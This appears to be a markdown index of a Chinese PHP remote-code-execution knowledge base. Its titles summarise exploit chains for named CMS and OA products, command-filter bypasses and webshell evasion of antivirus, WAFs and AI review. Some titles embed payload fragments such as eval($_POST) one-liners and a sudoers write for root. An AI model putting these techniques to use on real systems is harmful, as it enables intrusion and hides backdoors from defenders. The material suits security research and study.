| [XYHCMS 3.6 后台网站设置写 site.php：<?php 黑名单被 <?= 短标签绕过，配置值落盘即被执行](web-php-rce-xyhcms-site-config-shorttag-filter-bypass.md) | verified | high | 2026-12-13 |
| [YCCMS 3.4 Factory.setAction eval 拼接 $a：file_exists 用 $a 拼路径可被 //../ 归一化绕过，/config/count.php?a=Factory();@eval(...);//../ 未授权 RCE](web-php-rce-yccms-factory-eval-file-exists-bypass.md) | verified | high | 2026-11-17 |
| [Yii 菜单 href 表达式求值 + disable_functions 绕过：分段写 PHP 入口并用 pcntl_exec 读 flag](web-php-rce-yii-menu-href-expression-eval-disable-functions-bypass.md) | verified | high | 2026-11-06 |
| [YOUKE365 后台广告 adver_etips 未 addslashes 拼入缓存 PHP 数组：write_cache 生成 data/static/advers.php 时用引号/括号上下闭合注入代码（htmlspecialchars 禁 > 时以 ;array(array(' 续接）](web-php-rce-youke365-adver-etips-unescaped-cache-php-array-code-injection.md) | verified | high | 2026-12-20 |
| [YouPHPTube-Encoder 2.3 未授权命令注入：base64Url 解码后拼进 ffmpeg 命令（getImage/getImageMP4/getSpiritsFromVideo，CVE-2019-5127/5128/5129）](web-php-rce-youphptube-encoder-base64url-ffmpeg-command-injection.md) | verified | high | 2026-12-14 |
| [Yxcms 演示公告泄露默认后台口令 admin/123456 + 前台模板文件管理新建 x.php：模板目录在 Web 根内直接解析 getshell](web-php-rce-yxcms-default-admin-template-file-webshell.md) | verified | high | 2026-11-10 |
| [YzmCMS 支付回调 pay_callback 未授权 RCE：out_trade_no 数组 [0]=eq 命中分支后 [2]([1]) 任意函数调用执行 phpinfo/system](web-php-rce-yzmcms-pay-callback-array-function-call.md) | verified | high | 2026-12-11 |
| [Z-BlogPHP AppCentre plugin_edit.php 插件 ID 校验正则缺 $ 锚点：app_id 注入 `AppCentre') || eval($_POST[z]))?>` 经模板 <%appid%> 替换写入 main.php 成管理员一句话（CVE-2018-8893）](web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection.md) | verified | high | 2026-12-21 |
| [ZBZCMS run_ajax.php 未授权任意文件写入：run=wenjian_edit 直收 path/neirong 调 file_put_contents，test.php 落盘即执行 phpinfo](web-php-rce-zbzcms-run-ajax-wenjian-edit-file-write.md) | verified | high | 2026-11-16 |
| [ZhiCms 后台基础设置写入 siteconfig.php：POST 值直拼 PHP 数组，闭合引号注入 system()/eval 致 RCE](web-php-rce-zhicms-manage-set-siteconfig-write.md) | verified | high | 2026-11-11 |
| [ZZCMS 安装向导重装绕过：只改 step 跳过 install.lock 检测，extract 覆盖 url 变量把 PHP 代码写进 inc/config.php getshell](web-php-rce-zzcms-install-step-lock-bypass-extract-config-code-injection.md) | verified | high | 2026-12-14 |
| [ZzzCMS 1.7.5 前台 search keys 模板注入：{if:array_map(...)}{endif} 调用任意函数并以 yizogi Cookie 回显探测](web-php-rce-zzzcms-search-keys-array-map-template-probe.md) | verified | medium | 2026-11-15 |
| [ZzzCMS 1.8.4 前台 search keys 模板注入 RCE：反引号命令执行与 hex2bin/dechex 函数名构造绕过 danger_key 黑名单](web-php-rce-zzzcms-search-keys-backtick-hex2bin-bypass.md) | verified | medium | 2026-11-18 |
| [ZZZCMS zzzphp 1.6.1 后台改 index.html 注入 {if:phpinfo()}：开启缓存后经 zzz_client.php iscache 分支进入 parserIfLabel eval（CVE-2019-9041 替代利用链）](web-php-rce-zzzcms-iscache-branch-index-template-iflabel-eval.md) | verified | high | 2026-12-17 |
| [ZzzCMS 后台模板编辑写入 {if:assert()} 标签 getshell](web-php-rce-zzzcms-admin-template-assert-webshell.md) | verified | medium | 2026-11-08 |
| [zzzphp 模板 {if:} 标签 eval 代码执行：danger_key 单次替换双写还原 + get_defined_vars 绕过写 Webshell（CNVD-2019-21998）](web-php-rce-zzzphp-iflabel-eval-danger-key-doublewrite-getdefinedvars.md) | verified | medium | 2026-12-15 |
| [上传 .htaccess 新增 PHP 解析后缀并开 zend.multibyte/zend.detect_unicode：UTF-16BE 编码的 PHP 马绕过 `<?` 内容扫描，配 XBM](web-php-rce-htaccess-utf16be-zend-multibyte-xbm-upload-webshell.md) | verified | medium | 2026-12-15 |
| [上传文件名注入 mv -S 选项，利用备份后缀把脚本文件改名为 .php](web-php-rce-mv-option-injection-suffix-webshell.md) | verified | high | 2026-11-05 |
| [上传点限制文件 ≤8 字节但允许任意后缀：用 8 字节 <?=`ls`; 一句话 webshell（短 echo 标签 <?= 加反引号命令执行）拿 RCE](web-php-rce-minimal-8byte-shorttag-backtick-webshell-upload-size-limit.md) | verified | high | 2026-12-20 |
| [会话随机密钥 + AES 加密的 PHP 一句话木马：GET 握手换 key，POST 加密串 openssl_decrypt 后按 func|param 做可变函数调用](web-php-rce-encrypted-webshell-session-key-aes-variable-function.md) | verified | high | 2026-12-20 |
| [信呼 OA copymode 任意文件写入：name 拼接 PHP 代码并访问 Model.php 执行](web-php-rce-xinhu-oa-copymode-file-write.md) | verified | high | 2026-11-05 |
| [信呼 OA copymode 写马被 AV 拦截后的免杀绕过：get_defined_vars 读 Cookie 参数并二次写入 WebShell](web-php-rce-xinhu-copymode-get-defined-vars-av-bypass.md) | verified | high | 2026-11-07 |
| [信呼OA getmfilvAction 二阶文件写入 RCE：fname 注入改写 file 记录 filepathout/fileext，二次请求让 createtxt 把远程内容写成 .php](web-php-rce-xinhu-getmfilv-file-record-createtxt-php.md) | verified | high | 2026-12-10 |
| [信呼OA v2.6.3 flowAction::inputAction 用 flow_set 的 name/num 生成 mode_*Action.php：注释闭合注入 eval 直接 RCE](web-php-rce-xinhu-flowaction-inputaction-generated-mode-file-comment-breakout.md) | verified | high | 2026-11-08 |
| [信呼OA 系统设置保存写 webmainConfig.php：伪注释块 //[...//] 实为行注释，设置值拼在 //] 前成为可执行 eval 后门](web-php-rce-xinhu-savecog-config-comment-line-eval-backdoor.md) | verified | medium | 2026-12-13 |
| [内网运维面板 log_file 参数拼进 shell 命令：先 `;id;#` 打通命令执行，再写 sudoers 换 root](web-php-rce-monitor-log-file-param-shell-write-sudoers-root.md) | verified | high | 2026-11-08 |
| [内置函数名全黑名单 + 长度受限的 eval jail 绕过：点拼接函数名、chr(95) 造下划线、$_GET 数组承载 proc_open 参数](web-php-rce-eval-jail-internal-function-blacklist-get-array-proc-open.md) | verified | high | 2026-12-14 |
| [写入点被前置「<?php exit();?>」封死时，用 php://filter/write=convert.base64-decode 剥离前缀并对齐填充，让后面的 base64 载荷照常落成 PHP 代码](web-php-rce-put-contents-exit-prefix-base64-decode-webshell.md) | verified | low | 2026-11-09 |
| [写文件内容只留符号时：用 `[]` 转 'Array'、布尔比较结果作下标取 r/a 并自增，构造无字母数字的 file_get_contents 调用](web-php-rce-no-alnum-array-string-boolean-index-self-increment.md) | verified | high | 2026-12-14 |
| [冰蝎 PHP 马 strrev 逆置加第三方 EnPHP 整文件混淆：过 D盾/河马/阿里/百度/VT 并保持冰蝎连接](web-php-rce-behinder-strrev-enphp-encoder-scanner-bypass.md) | verified | medium | 2026-11-15 |
| [冷门回调函数作 sink：array_uintersect_uassoc 的比较器参数直接执行 assert，文件里没有 eval/assert/array_map 关键字](web-php-rce-webshell-obscure-callback-uintersect.md) | verified | medium | 2026-11-08 |
| [参数变换型 PHP 免杀马：base64(num) 往返 + substr 掐头去尾 + pack('H*') 解码后 eval](web-php-rce-webshell-pack-hex-substr-param-encode.md) | verified | high | 2026-11-12 |
| [双引号内变量进 sed 替换表达式：分号接 GNU sed e 命令执行 shell](web-php-rce-sed-replacement-expression-e-command-injection.md) | verified | high | 2026-11-12 |
| [变量覆盖过 D盾：extract($_POST) / parse_str 改写预声明变量，用反引号运算符执行命令](web-php-rce-webshell-extract-parse-str-overwrite-backtick-dshield.md) | verified | medium | 2026-12-18 |
| [只过滤 $_GET/$_POST/$_COOKIE 却用 $_REQUEST 取值：intval 校验通过但 $_REQUEST 保留原始换行，拼进 FTP 命令造成协议命令注入](web-php-rce-request-superglobal-newline-ftp-injection.md) | verified | high | 2026-12-13 |
| [后台 SQL 执行功能 getshell：select 被跳过时用 create/insert 把 PHP 写进 general_log 文件](web-php-rce-kyxscms-admin-sqlexecute-general-log-webshell.md) | verified | high | 2026-12-14 |
| [后台会员整合 sync 把 flag=4 用户名 var_export 写入 data 目录 .php 日志：用户名注入 PHP 代码直接访问执行](web-php-rce-member-integrate-sync-ignorelist-username-log-webshell.md) | verified | high | 2026-12-14 |
| [后台模板管理 $mb 换行注入覆盖 .htaccess：SetHandler application/x-httpd-php 让上传文件当 PHP 解析](web-php-rce-cms-template-mb-newline-inject-htaccess-sethandler-getshell.md) | verified | medium | 2026-11-17 |
| [后台远程升级 admin_update.php：pakname 路径穿越 ../ 让远端接口拉取主站上把 action 回显进 SQL 报错的页面，curl 写回调把响应体 file_put_contents 追加进 kss_tool/_webup.php，双编码 %2520 保空格写入 <?php eval($_POST[aye]);?>](web-php-rce-admin-update-pakname-traversal-reflected-sqli-write-webup.md) | verified | high | 2026-12-20 |
| [后台配置保存用 preg_replace 重写 config.php：替换值未转义 $1 与逗号，借反引用闭合引号插入 eval 执行](web-php-rce-preg-replace-replacement-backreference-config-inject.md) | verified | high | 2026-12-14 |
| [命令名黑名单下的 Bash 参数展开拼装：间接引用/数组/切片/位置参数/前后缀裁剪/替换/命令替换把被禁命令拆成无害片段](web-php-rce-command-name-blacklist-bash-param-expansion-compose.md) | verified | medium | 2026-12-13 |
| [命令执行代码在用户命令后追加「> /dev/null 2>&1」致无回显：用分号截断重定向让前置命令输出可见](web-php-rce-appended-redirect-separator-visible-output.md) | verified | high | 2026-12-12 |
| [命令执行接口以 X-Forwarded-For 做 IP 白名单：伪造头绕过限制后用 `;` 拼接命令读取任意文件](web-php-rce-xff-spoof-ip-allowlist-command-injection.md) | verified | medium | 2026-11-09 |
| [命令执行黑名单同时过滤函数名与空格：passthru 替代 + Tab/IFS + 通配符](web-php-rce-command-space-blacklist-tab-passthru.md) | verified | high | 2026-11-05 |
| [命令执行黑名单过滤 `/` 与 `>` 时用 `|tee` 落盘写马、用相对路径取 flag](web-php-rce-blacklist-no-slash-no-redirect-tee-write-webshell.md) | verified | medium | 2026-11-09 |
| [命令注入空格与斜杠过滤绕过：${IFS}/重定向/花括号/$'\x20' 替代空格，${HOME:0:1}/tr 重建斜杠](web-php-rce-command-injection-space-slash-filter-bypass.md) | verified | high | 2026-11-11 |
| [命令注入黑名单 + 字符集白名单绕过：base64 -d | tee 写 WebShell](web-php-rce-command-injection-blacklist-base64-tee-webshell.md) | verified | high | 2026-11-05 |
| [命令白名单 ^[a-zA-Z]+ [0-9a-zA-Z/*]+$ 且长度≤9 的绕过：busybox sh /t*/p* 用 glob 执行 PHP 上传临时文件（并发条件竞争）](web-php-rce-regex-whitelist-sh-glob-tmp-upload-race.md) | verified | high | 2026-12-19 |
| [命令长度 <8 的 exec 注入：>文件名 分片 + ls -t 按时间排序写脚本 + sh 执行](web-php-rce-short-command-ls-t-ordered-script-assembly.md) | verified | medium | 2026-12-13 |
| [命令长度 ≤5 的 exec 注入：用 5 字符以内的 >文件名 分片自举出 ls -t>g 脚本（ls>_、sh _），再把长命令拆成文件名经 ls -t>g 排序写入 g 后 sh g 执行](web-php-rce-five-char-command-length-limit-ls-t-bootstrap-script-assembly.md) | verified | medium | 2026-12-18 |
| [命令长度<6 且禁用 nl：用 `od /*` 八进制转储根目录文件还原 flag](web-php-rce-short-command-od-wildcard-octal-root-read.md) | verified | medium | 2026-11-08 |
| [哥斯拉 PHP payload 命令执行降级链：system→passthru→shell_exec→exec→popen→proc_open→COM→pcntl_exec→Shellshock](web-php-rce-godzilla-payload-command-exec-fallback-chain.md) | verified | medium | 2026-11-09 |
| [哥斯拉 PHP 魔改 WebShell：一阶段 payload 入 session + AES-128-ECB Base64 + username/password 伪装](web-php-rce-godzilla-aes-session-webshell-disguise.md) | verified | high | 2026-11-05 |
| [哥斯拉 PHP_XOR_BASE64 马多版本兼容魔改：类封装 + 关键变量中转打断 D盾 追踪 + goto 整文件混淆，过阿里/D盾/百度/长亭/河马](web-php-rce-godzilla-xor-base64-multiversion-scanner-bypass.md) | verified | high | 2026-11-15 |
| [哥斯拉自定义 Cryption 栅栏加密混淆流量：Base64→3 栏栅栏→Base64 与配套 PHP 马](web-php-rce-godzilla-railfence-custom-cryption-traffic.md) | verified | high | 2026-11-09 |
| [哥斯拉默认 PHP_XOR_BASE64 加密器生成 WebShell 免杀 Windows Defender：静态扫描零告警 + 动态连接执行命令](web-php-rce-godzilla-default-php-xor-base64-encoder-defender-bypass.md) | verified | high | 2026-11-14 |
| [域名后缀白名单 + exec('curl "'.$host.'"')：任意 scheme://"|命令;"目标域 让 host 以白名单域结尾并闭合双引号注入命令](web-php-rce-url-host-suffix-quote-curl-command-injection.md) | verified | high | 2026-12-13 |
| [媒体缩略图接口 ffmpeg/avconv 命令拼接注入：transport 参数 `||(...)#` 借 debug 回显执行 id](web-php-rce-thumb-ffmpeg-rtsp-transport-command-injection.md) | verified | high | 2026-12-11 |
| [安装向导未转义数据库名写入 config.php 导致代码执行](web-php-rce-install-config-unescaped-dbname.md) | verified | high | 2026-11-05 |
| [宝塔 WAF 拦截明文 WebShell 时：base64 eval 中转 + copy() 让服务器端远程拉取哥斯拉 PHP_EVAL_XOR_BASE64 马，加密流量继续绕过 WAF](web-php-rce-bt-waf-copy-remote-godzilla-encoded-shell.md) | verified | medium | 2026-11-16 |
| [已控危险函数时绕过安全狗内容检测：/./ 路径混淆读敏感文件与 base64 管道编码执行敏感命令](web-php-rce-safedog-content-filter-path-obfuscation-base64-pipe.md) | verified | high | 2026-11-22 |
| [帝国CMS 7.5 及之前后台执行 SQL 语句代码注入（CVE-2018-19462）：DoRunQuery 过滤不严，INTO OUTFILE 写 PHP 马](web-php-rce-empirecms-admin-sql-exec-dorunquery-into-outfile.md) | verified | high | 2026-11-17 |
| [帝国CMS 7.5 后台「增加自定义页面」：pagetext 未过滤写入 e/data/tmp 模板并被 include 执行，ob_get_contents 捕获输出再回写根目录 shell.php](web-php-rce-empirecms-admin-adduserpage-pagetext-include-ob-write-shell.md) | verified | medium | 2026-12-14 |
| [帝国CMS 后台模板功能写 PHP getshell：新增首页方案模板内容嵌入 PHP，启用后于 e/admin/template/ 生成 shell.php](web-php-rce-empirecms-admin-template-plan-php-webshell.md) | verified | high | 2026-12-11 |
| [应用把请求参数 error_log 写入 Web 目录下 .php 日志：参数中注入 PHP 代码后直接访问日志 getshell](web-php-rce-error-log-request-param-webroot-php-log-webshell.md) | verified | high | 2026-11-17 |
| [执法视音频综合管理平台未授权 RCE：Yii accessRules 允许 third 控制器匿名访问，cloudKey 弱比较 0x0 绕过校验后 exec 拼接 date/time 参数命令注入](web-php-rce-yii-av-platform-third-timesyn-cloudkey-0x0-command-injection.md) | verified | high | 2026-12-13 |
| [指令集随机化防护下通过源码泄露、短标签爆破或内建函数枚举恢复随机化函数名](web-php-rce-isr-randomized-function-name-recovery.md) | verified | medium | 2026-11-05 |
| [排序字段拼进 create_function 比较函数体：usort 回调代码注入执行任意 PHP](web-php-rce-usort-create-function-order-concat-injection.md) | verified | high | 2026-12-14 |
| [插件机制把 Schema/mysql.php 当代码 require：后台 archive_url 下载恶意插件包，扫描即执行任意 PHP](web-php-rce-plugin-schema-mysql-require-archive-url.md) | verified | high | 2026-12-13 |
| [文件写接口文件名正则+内容关键字双过滤：.htaccess 关闭 PCRE 回溯绕过 preg_match，再用 php://filter/write=base64-decode 写 auto_append 自包含 .htaccess 执行 PHP](web-php-rce-filename-regex-pcre-bypass-phpfilter-base64-htaccess-autoappend-rce.md) | verified | high | 2026-12-15 |
| [无参数 RCE 构造点号 . 的备用链：phpversion 三角函数链与 crypt+hebrevc+ord+chr（localeconv/current 不可用时）](web-php-rce-no-quote-dot-construction-phpversion-crypt.md) | verified | medium | 2026-11-17 |
| [无参数 RCE 的 $_FILES 通道：GET/POST/COOKIE 不可用时用 get_defined_vars 的 end+pos 取上传文件名当代码执行](web-php-rce-no-param-get-defined-vars-files-channel.md) | verified | medium | 2026-11-16 |
| [无参数 RCE 的函数黑名单 fuzz：枚举内置函数找可用链，chr(strrev(uniqid())) 概率构造点号并条件竞争读文件](web-php-rce-no-param-blacklist-fuzz-uniqid-dot-race.md) | verified | high | 2026-12-14 |
| [无参数 RCE 请求头通道：eval(end(getallheaders())) 取最后请求头执行，pos/current 被禁时用 array_shift+die 组合](web-php-rce-no-param-header-channel-end-array-shift.md) | verified | high | 2026-11-16 |
| [无参数 RCE：正则只允许无参函数调用时用 get_defined_vars 取回外部参数](web-php-rce-no-param-get-defined-vars.md) | verified | high | 2026-11-05 |
| [无回显命令执行：把目标文件 cp 覆盖到一个已存在的 .php 路径上，再直接访问把它当纯文本读出来](web-php-rce-blind-copy-target-over-existing-php-file.md) | verified | high | 2026-11-09 |
| [无回显命令注入过滤空格与关键词：$IFS$9 顶空格、ec\ho 与 sell.ph\p 反斜杠拆词，echo 重定向写一句话木马](web-php-rce-ifs-backslash-filter-write-webshell.md) | verified | high | 2026-12-10 |
| [无回显无写文件的命令执行：用「head -c n /flag | tail -c 1」+ 条件 sleep 做时间布尔盲注逐字符取 flag](web-php-blind-rce-time-oracle-ifs-base64-char-bruteforce.md) | verified | high | 2026-11-09 |
| [无字母命令执行：用 glob 字符类 [@-[] 匹配 PHP 上传临时文件名并 source 执行](web-php-rce-command-glob-tmp-upload-charclass-source.md) | verified | high | 2026-11-16 |
| [无字母数字 eval 反引号内取反插值构造 $_GET：任意 GET 参数当 shell 命令执行](web-php-rce-no-alnum-backtick-tilde-get-interpolation.md) | verified | medium | 2026-11-20 |
| [无字母数字 PHP webshell（取反法）：中文 UTF-8 字节 {n} 取位后按位取反拼出 ASSERT/_POST](web-php-rce-no-alnum-bitwise-not-chinese-char.md) | verified | medium | 2026-11-17 |
| [无字母数字 PHP webshell（异或法）：用 %01^` 等非字母数字对逐字节异或拼出 assert/_POST](web-php-rce-no-alnum-xor-encoded-string-construction.md) | verified | high | 2026-11-17 |
| [无字母数字 RCE 函数调用构造：取反字节数组元素加 false 下标取回函数名后调用（PHP 7 未定义常量当字符串）](web-php-rce-no-alnum-array-literal-false-index-call.md) | verified | medium | 2026-11-17 |
| [日志过滤参数拼接进 shell 命令，用 ${IFS} 绕过空格黑名单执行命令](web-php-rce-ifs-space-bypass-command-injection.md) | verified | high | 2026-11-08 |
| [易优CMS 后台图片马上传 + 模板 include 标签包含执行：GIF89a 头混入 PHP，后台上传后编辑 template/pc/index.htm 引图，前台回显命令结果](web-php-rce-eyoucms-backend-image-horse-template-include.md) | verified | high | 2026-12-13 |
| [易优CMS 后台模板编辑写入 <?=exec()?>：template/pc/index.htm 末尾注 PHP 执行命令](web-php-rce-eyoucms-backend-template-php-exec-webshell.md) | verified | medium | 2026-12-10 |
| [极致CMS 后台插件市场安装在线编辑模板插件：fileManage 编辑器直接改写已有 PHP 文件写一句话 getshell](web-php-rce-jizhicms-plugin-store-filemanage-editor-webshell.md) | verified | medium | 2026-11-17 |
| [极致CMS 后台插件更新任意下载+解压：download_url 拉取 zip 到 cache/update，解压后 A/exts/ 落地 PHP webshell](web-php-rce-jizhicms-plugin-update-download-unzip-webshell.md) | verified | medium | 2026-11-07 |
| [某 CMS 5.3.19 CVE-2017-11347 补丁绕过：physical.php 的 Copyfile 源/目的路径仍由 valphy 控制，上传含 PHP 的 ico 后经 Windows 反斜杠穿越复制到 about/shell.php getshell](web-php-rce-cms5-physical-copyfile-icon-backslash-getshell.md) | verified | high | 2026-12-21 |
| [某 CMS 5.x 后台 olupdate.php SQL 导出写文件缺陷：sqlfile 传字符串使 is_array 判假、$string 保持请求值；tableid 调大到 ≥ 表数跳过 $sqlfile[] 赋值报错，file_put_contents 写 update/<addr>/sqlist.php getshell](web-php-rce-cms5-olupdate-sqlfile-string-sqlist-write.md) | verified | high | 2026-12-21 |
| [某 CMS 5.x 后台 physical.php Copyindx 把 $type 直接插进模板写 xxx/index.php：op=3 传 valphy 的 val[2] 作 $type 构造 PHP 代码注入 getshell（无需上传图片，可结合 CSRF 一键触发）](web-php-rce-cms5-physical-copyindx-fmodule-type-injection.md) | verified | medium | 2026-12-21 |
| [某协同办公系统内置 IM 聊天模块默认 AES 密钥 + 未授权加密分发：可控 method 经 call_user_func_array 调用控制器继承链 public 方法，DAO query 写库添加管理员接管后台](web-php-rce-collab-office-im-default-aes-key-method-dispatch-admin-takeover.md) | verified | medium | 2026-12-21 |
| [某协同办公系统后台「计划任务」功能直接执行系统命令：五列时间表达式 + 命令字段按计划交给系统 shell，原文以 dir 重定向输出到 Web 目录 a.php 演示管理员到命令执行](web-php-rce-collab-office-admin-cron-command-exec.md) | verified | medium | 2026-12-21 |
| [某协同办公系统安装向导配置字段未过滤直接写入 PHP 配置文件：建表前缀填 ';phpinfo();// 闭合单引号注入代码 Getshell（删配置触发重装后利用）](web-php-rce-collab-office-install-prefix-config-injection-getshell.md) | verified | medium | 2026-12-21 |
| [某开源多用户商城系统前台代码注入：全局转义只处理 $_GET/$_POST/$_COOKIE 漏掉 $_FILES，上传文件名后缀被存入错误数组后传入 Lang::get()→strtokey() 拼出 $GLOBALS 字符串送 eval，单引号逃逸执行 PHP（filename 改 1.png'xor(phpinfo())or'）](web-php-rce-mall-cms-lang-get-strtokey-eval-upload-ext-injection.md) | verified | high | 2026-12-21 |
| [某电商 CMS 低版本前台任意代码执行：配置先加载后 $$key 全局变量注册（无 addslashes）覆盖 $ym_allsort/$ym_idsort，global_news.php 的 eval 拼接 code 字段单引号逃逸执行 PHP 代码](web-php-rce-ecommerce-cms-config-load-order-var-overwrite-news-eval-escape.md) | verified | high | 2026-12-20 |
| [栅栏加密藏函数名字母 + 辅助函数间接取 POST：绕过河马/安全狗/SHELLPUB 的 PHP 木马](web-php-rce-webshell-railfence-function-name-helper-post.md) | verified | high | 2026-11-09 |
| [检测器把用户代码写入 PHP 日志并 require_once：双引号内 ${input(0)(input(1))} 插值执行，危险词拆到其它参数绕黑名单](web-php-rce-self-log-write-require-once-interpolation.md) | verified | high | 2026-12-13 |
| [沙盒检测的信息不对称绕过：回调函数名取自已控请求头（Accept / Cookie / Referer），平台试执行缺该值无法复现，连接时携带即恢复 assert](web-php-rce-webshell-header-derived-callback-sandbox-asymmetry.md) | verified | medium | 2026-12-21 |
| [沙盒检测绕过——利用检测平台重命名脚本：回调函数名由 substr(__FILE__,-5,-4) 异或生成 assert，重命名后试执行无法复现](web-php-rce-webshell-sandbox-rename-fileinfo-differential-evasion.md) | verified | medium | 2026-12-21 |
| [注释与 NUL 序列灌入 + 伪语法错误：用垃圾代码撑大文件让静态解析器与 AI 判读提前放弃](web-php-rce-webshell-junk-comment-nul-padding.md) | verified | medium | 2026-11-08 |
| [海洋CMS search.php searchtype=5 的 area 参数被 eval：提交 area=eval($_POST[muma]) 即任意 PHP 代码执行 getshell](web-php-rce-seacms-search-area-eval-code-exec.md) | verified | medium | 2026-12-17 |
| [海洋CMS search.php 模板代码执行与 WAF 函数黑名单绕过](web-php-rce-seacms-search-template-code-execution.md) | verified | high | 2026-11-04 |
| [漫画 CMS 后台支付控制器未鉴权：index 把 json 参数原文 file_put_contents 进 config/payment.php，配置加载 include 触发任意 PHP 代码执行](web-php-rce-xiaohuanxiong-payment-controller-config-file-write.md) | verified | high | 2026-12-13 |
| [用 ReflectionClass::getDocComment 把危险代码藏在类注释里：substr 切片后交 eval 执行](web-php-rce-webshell-doccomment-string-carrier.md) | verified | medium | 2026-11-08 |
| [留言墙 file 参数决定写入文件：改 file=graffiti.php 把一句话木马写进可解析 PHP getshell](web-php-rce-message-board-file-param-arbitrary-write-webshell.md) | verified | high | 2026-11-13 |
| [禅道 12.4.2 CNVD-2020-121325：client/download 的 link 参数 base64 任意 URL 下载，写入 data/client/ 落地 PHP webshell](web-php-rce-zentao-cnvd-2020-121325-link-download-webshell.md) | verified | high | 2026-11-07 |
| [禅道 16.x–17.4 repo 更新 SCM=Subversion：client 参数经 setEngine/getSVNVersion 拼入 exec 命令注入](web-php-rce-zentao-repo-svn-client-command-injection.md) | verified | medium | 2026-11-13 |
| [禅道 misc/captcha 任意 session 键 + repo 创建/编辑：SCM=Subversion 时 client 参数进 exec，仅凭前台 zentaosid 即可命令执行](web-php-rce-zentao-captcha-session-repo-checkconnection-exec.md) | verified | high | 2026-11-09 |
| [禅道 Pro CVE-2020-7361：repo-create 的 client 参数在 SCM=Git 分支拼入 exec，管理员会话命令注入](web-php-rce-zentao-repo-create-client-git-exec-cve-2020-7361.md) | verified | high | 2026-11-18 |
| [稻草人企业站 1.1.5 安装向导 tablepre 未转义写入 include/config.db.php：闭合单引号注入 PHP 代码 getshell](web-php-rce-dcr-cms-install-tablepre-config-injection.md) | verified | high | 2026-11-22 |
| [算法生成数组当字节载体：把函数名切成 ASCII 值塞进噪声数组，用状态机派生偏移量切片还原](web-php-rce-webshell-algorithmic-array-byte-carrier.md) | verified | medium | 2026-11-08 |
| [纯 PHP 文件函数解析 ELF 劫持 GOT + /proc/self/mem 注入 shellcode：绕过 disable_functions 与宝塔 RASP 命令执行拦截](web-php-rce-got-hijack-proc-self-mem-shellcode-disable-functions-rasp-bypass.md) | verified | high | 2026-11-22 |
| [组合命令与敏感路径的字面量过滤绕过：Tab 分隔、数组展开、多余首参数、路径归一化与通配符把 ls -al 和 /etc/passwd 打散后由 shell 重组](web-php-rce-command-string-path-literal-filter-split-normalize-bypass.md) | verified | medium | 2026-12-13 |
| [网康下一代防火墙前台 RCE：未授权 Ext.Direct RPC 分发调用 SSLVPN_Resource::deleteImage 的 shell_exec 命令注入](web-php-rce-wangkang-ngfw-direct-rpc-command-injection.md) | verified | high | 2026-11-17 |
| [网管运维面板 sshpass 与版本查询接口命令拼接注入：过滤 &&、||、重定向与反引号却漏 $()，命令替换盲执行并 curl 带外回显](web-php-rce-sshpass-netops-panel-dollar-paren-bypass.md) | verified | high | 2026-11-20 |
| [自定义 Zend 扩展在 compile_file 阶段 RC4 解密源码：LFI 读 .so 逆向密钥后上传加密 Webshell](web-php-rce-zend-extension-rc4-compile-file-encrypted-webshell.md) | verified | high | 2026-11-14 |
| [自实现 escapeshellarg_jp 只补反斜杠不闭合引号：password 传 `';ls;#` 逃出单引号注释掉后续命令](web-php-rce-escapeshellarg-jp-custom-escape-quote-semicolon.md) | verified | high | 2026-11-08 |
| [菜刀类 webshell 请求插入 %00/%01 控制字符绕过 WAF 样本特征：eval 与括号间、base64 串内插字符使样本匹配失配而 PHP 仍执行](web-php-rce-webshell-request-control-char-waf-sample-bypass.md) | verified | medium | 2026-12-22 |
| [蓝天采集器 v2.3.1 后台 installPlugin 任意 PHP 文件写入：伪造 Origin 过白名单 + 注释隐藏命名空间/类名绕过校验后 eval 执行](web-php-rce-skycaiji-installplugin-origin-whitelist-write-eval.md) | verified | high | 2026-11-22 |
| [蚁剑 LD_PRELOAD 插件绕过 disable_functions：上传 .so 与 .antproxy.php，经本地 PHP 服务器代理执行 GET 命令](web-php-rce-disable-functions-ldpreload-antsword-proxy.md) | verified | medium | 2026-11-08 |
| [蚁剑不可用时改用哥斯拉：php7-gc-bypass 载荷绕过 disable_functions/open_basedir 执行命令与跨目录文件管理，工具被查杀则 base64 文本上传后解码](web-php-rce-godzilla-php7-gc-bypass-disable-functions.md) | verified | medium | 2026-11-17 |
| [蚁剑返回包 AES-256-CFB 动态密钥解码器：asoutput 注入 asenc 加密回显，decode_str/decode_buff 客户端解密，响应流量只见密文](web-php-rce-webshell-aes-cfb-dynamic-key-response-encoder.md) | verified | high | 2026-12-14 |
| [蚁剑随机 Cookie 动态密钥编码器：每次请求用 PHPSESSID 头承载随机 XOR 密钥，规避固定密钥与握手流量特征](web-php-rce-webshell-random-cookie-dynamic-key-xor-encoder.md) | verified | high | 2026-12-14 |
| [表单写文件型无字母数字 webshell：message 限 40 字符只许符号、type 后缀可 ../ 穿越落盘 webroot；<?= 短标签 + 反引号 + shell ? 通配（/???/??? 即 /bin/cat）+ > 重定向到符号文件名读出源码](web-php-rce-form-file-write-no-alnum-shorttag-backtick-glob-type-suffix-traversal.md) | verified | high | 2026-12-21 |
| [解谜状态机门控 WebShell：RCE 藏在「方块全等」判定之后，静态与沙箱只看到游戏逻辑](web-php-rce-webshell-puzzle-state-gate-av-bypass.md) | verified | medium | 2026-11-08 |
| [超长输入触发 PCRE 回溯上限：preg_match 返回 false 被当“未匹配”，绕过正则黑名单上传 WebShell](web-php-rce-pcre-backtrack-limit-false-filter-bypass.md) | verified | high | 2026-11-09 |
| [迅睿CMS v4.3.3-v4.5.1 后台任务队列写入 cron.php 配置致 RCE：json_encode 不转义单引号闭合字符串](web-php-rce-xunruicms-cron-config-write-include-rce.md) | verified | high | 2026-11-15 |
| [迅睿CMS v4.5.0-v4.5.1 前台模板函数调用注入：mid 传 action=function 任意调用 file_put_contents/phpinfo](web-php-rce-xunruicms-api-template-function-call-injection.md) | verified | medium | 2026-11-15 |
| [过滤逻辑写在同目录可写的 PHP 文件里：先命令执行读出 no.php 确认它是 WAF，再 rm 掉它使限制失效，随后通配符 cat 根目录取 flag](web-php-rce-deletable-waf-prepend-file-bypass.md) | verified | medium | 2026-11-09 |
| [远程文件下载功能 explode 域名白名单用 URL userinfo @ 绕过，curl/readfile 内容 fopen 写入 Web 目录 PHP getshell](web-php-rce-remote-fetch-url-userinfo-allowlist-bypass-php-write.md) | verified | high | 2026-11-16 |
| [通达OA V11.6 任意文件删除删掉 inc/auth.inc.php 使 upload.php 未授权，再用 repkid=../ 穿越把 _shell.php 写进 webroot](web-php-rce-tongda-oa-v116-file-delete-auth-upload-traversal.md) | verified | high | 2026-11-20 |
